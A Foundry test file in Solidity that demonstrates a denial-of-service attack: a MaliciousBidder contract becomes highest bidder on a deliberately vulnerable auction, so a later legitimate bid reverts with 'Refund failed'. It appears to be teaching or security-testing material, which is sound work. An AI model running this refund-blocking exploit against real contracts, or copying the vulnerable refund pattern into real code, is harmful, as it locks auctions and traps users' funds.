// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import "forge-std/Test.sol";
import {DosAuction} from "../src/vulnerable/DosAuction.sol";
import {MaliciousBidder} from "../src/vulnerable/MaliciousBidder.sol";

contract DosAuctionTest is Test {
    DosAuction auction;
    MaliciousBidder attacker;

    function setUp() public {
        auction = new DosAuction();
        attacker = new MaliciousBidder();
    }

    function testDosAttack() public {
        // The malicious contract becomes the highest bidder
        vm.deal(address(attacker), 1 ether);
        vm.prank(address(attacker));
        auction.bid{value: 1 ether}();

        console.log("Highest bidder is attacker:", auction.highestBidder() == address(attacker));
        console.log("Highest bid:", auction.highestBid());

        // Now a normal, legitimate user tries to outbid them
        address bob = address(0x1);
        vm.deal(bob, 2 ether);
        vm.prank(bob);
        vm.expectRevert("Refund failed");
        auction.bid{value: 2 ether}();

        console.log("Bob's bid failed, auction is stuck with the attacker");
    }
}
